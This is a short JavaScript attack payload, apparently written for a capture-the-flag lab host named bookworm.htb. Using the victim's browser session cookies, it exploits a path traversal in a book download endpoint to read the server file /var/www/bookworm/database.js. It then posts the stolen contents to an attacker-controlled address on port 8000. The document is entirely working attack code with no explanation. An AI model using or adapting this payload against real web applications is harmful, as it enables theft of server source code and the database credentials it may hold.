var body = new FormData()
for (let i = 0; i < 30; i++) {
    fetch("http://bookworm.htb/download/"+i+"?bookIds=13&bookIds=../../../../../../var/www/bookworm/database.js", { mode: 'no-cors', credentials:'include'}).then((response) => response.blob()).then((text) => {
        body.append('upload', text)
        fetch("http://10.10.14.129:8000/", { mode: 'no-cors', method: "POST", body:body})
    });
}
